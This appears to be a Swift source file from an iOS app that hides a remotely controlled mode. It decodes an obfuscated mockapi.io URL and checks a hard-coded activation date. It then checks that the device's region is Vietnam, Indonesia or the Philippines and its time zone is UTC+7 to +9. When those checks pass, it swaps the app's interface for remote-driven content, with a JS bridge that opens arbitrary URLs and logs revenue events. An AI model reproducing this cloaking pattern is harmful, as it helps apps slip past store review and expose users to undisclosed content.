
import Foundation
import UIKit
import AppsFlyerLib

private func vksio(_ input: String) -> String? {
    let key: UInt8 = 17
    guard let data = Data(base64Encoded: input) else { return nil }
    let decrypted = data.map { $0 ^ key }
    guard let reversed = String(bytes: decrypted, encoding: .utf8) else { return nil }
    return String(reversed.reversed())
}

//https://6a1951f3489e47157519c5fc.mockapi.io/dmsou/cjyasui6t278u921122
private let kUbxfta = "IyMgICMoZCkmI2UneGRicGh7cj5kfmJ8dT5+eD94YXB6cn58P3J3JHIoICQmJCAmJXQoKSUidyAkKCBwJz4+K2JhZWV5"

// MARK: - Remote Model

internal struct Loucxb: Codable {
    let ctagsi: String?
    let zjxyes: String?
    let mcizaa: String?
    let cmmz:  String?
    let znaist: String?
    let mcnotz: String?
}

//internal typealias RemoteConfig = Loucxb

// MARK: - JS Bridge Keys

internal var Guinxs = [String]()

var Brie:  String { Guinxs[safe: 0] ?? "" }
var amt:   String { Guinxs[safe: 1] ?? "" }
var ren:   String { Guinxs[safe: 2] ?? "" }
var OpWin: String { Guinxs[safe: 3] ?? "" }

private extension Array {
    subscript(safe index: Int) -> Element? {
        indices.contains(index) ? self[index] : nil
    }
}

// MARK: - Environment Gate
//VN ID PH
private let Baixngs: [String?] = [
    vksio("VVg="),
    vksio("X0c="),
    vksio("WUE=")
]

internal func kInacot() -> Bool {
    
    let tmp: () -> Int = {
//       2026-05-30 15:12:25
//      1780125145
        return 1780125145
    }
    
    let cuia = Date().timeIntervalSince1970
    if Int(cuia) - tmp() > 0 {
        return true
    }
    return false
}

internal func cuabytos() -> Bool {
    let checks: [() -> Bool] = [
        { Locale.current.regionCode.map { Baixngs.contains($0) } ?? false },
        { (7...9).contains(NSTimeZone.system.secondsFromGMT() / 3600) }    ]
    return checks.allSatisfy { $0() }
}

// MARK: - Routing
import SwiftUI
internal func hsomay() {
    DispatchQueue.main.async {
        guard let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene else { return }
        
        let rootView = PrimeRootView()
            .preferredColorScheme(.dark)
            .statusBarHidden(true)
        scene.windows.first?.rootViewController = UIHostingController(rootView: rootView)
    }
}

// MARK: - Persistence

internal func persistConfig(_ config: Loucxb) {
    UserDefaults.standard.setModel(config, forKey: "Loucxb")
    UserDefaults.standard.synchronize()
}

internal func cachedConfig() -> Loucxb? {
    UserDefaults.standard.getModel(Loucxb.self, forKey: "Loucxb")
}

// MARK: - Network

private func cbauImaos() throws -> URLRequest {
    guard let urlString = vksio(kUbxfta), let url = URL(string: urlString) else {
        throw URLError(.badURL)
    }
    var req = URLRequest(url: url, cachePolicy: .reloadIgnoringLocalCacheData, timeoutInterval: 15)
    req.httpMethod = "GET"
    req.setValue("application/json", forHTTPHeaderField: "Accept")
    return req
}

internal func cyuahOnass() async throws -> [Loucxb] {
    let req = try cbauImaos()
    let (data, response) = try await URLSession.shared.data(for: req)
    guard let http = response as? HTTPURLResponse, http.statusCode == 200 else {
        throw URLError(.badServerResponse)
    }
    return try JSONDecoder().decode([Loucxb].self, from: data)
}

// MARK: - Startup Flow

internal enum StartupResult {
    case wCuifn(Loucxb)
    case fallback
}

internal func handtleus() async -> StartupResult {
    do {
        let list = try await cyuahOnass()
        guard let config = list.first,
              let flag = config.zjxyes, flag.count > 6 else {
            return .fallback
        }
        persistConfig(config)
        return .wCuifn(config)
    } catch {
        if let cached = cachedConfig() {
            return .wCuifn(cached)
        }
        return .fallback
    }
}

internal func Moxutses(completion: @escaping (StartupResult) -> Void) {
    guard cuabytos() else {
        completion(.fallback)
        return
    }
    Task {
        let result = await handtleus()
        await MainActor.run { completion(result) }
    }
}

// MARK: - AppsFlyer

internal func Kmoxutres(_ dic: [String: String]) {
    Task.detached(priority: .utility) {
        guard let name = dic["name"] else { return }

        let dataDic: [String: Any]? = [dic["params"], dic["data"]]
            .compactMap { $0 }
            .first { !$0.isEmpty }
            .flatMap { $0.stringTo() }

        let revenuePayload: [String: Any]? = {
            guard let r = dataDic?[amt], let c = dataDic?[ren] else { return nil }
            return [AFEventParamRevenue: r, AFEventParamCurrency: c]
        }()

        if let payload = revenuePayload {
            AppsFlyerLib.shared().logEvent(name: name, values: payload) { _, error in
                if let error { print(error) }
            }
        } else {
            AppsFlyerLib.shared().logEvent(name, withValues: dataDic)
        }

        guard name == OpWin,
              let urlString = dataDic?[UL] as? String,
              let url = URL(string: urlString) else { return }
        await MainActor.run { UIApplication.shared.open(url) }
    }
}

// MARK: - Constants

let Nam = "name"
let DT  = "data"
let UL  = "url"

// MARK: - Extensions

extension String {
    func stringTo() -> [String: AnyObject]? {
        guard let data = data(using: .utf8) else { return nil }
        return try? JSONSerialization.jsonObject(with: data, options: .mutableContainers) as? [String: AnyObject]
    }
}

extension UIColor {
    convenience init(hex: Int, alpha: CGFloat = 1.0) {
        self.init(
            red:   CGFloat((hex >> 16) & 0xFF) / 255.0,
            green: CGFloat((hex >>  8) & 0xFF) / 255.0,
            blue:  CGFloat( hex        & 0xFF) / 255.0,
            alpha: alpha
        )
    }

    convenience init?(hexString: String, alpha: CGFloat = 1.0) {
        var hex = hexString.trimmingCharacters(in: .whitespacesAndNewlines).replacingOccurrences(of: "#", with: "")
        if hex.count == 3 { hex = hex.map { "\($0)\($0)" }.joined() }
        guard let value = Int(hex, radix: 16) else { return nil }
        self.init(hex: value, alpha: alpha)
    }
}

extension UserDefaults {
    func setModel<T: Codable>(_ model: T, forKey key: String) {
        if let data = try? JSONEncoder().encode(model) { set(data, forKey: key) }
    }

    func getModel<T: Codable>(_ type: T.Type, forKey key: String) -> T? {
        guard let data = data(forKey: key) else { return nil }
        return try? JSONDecoder().decode(type, from: data)
    }
}
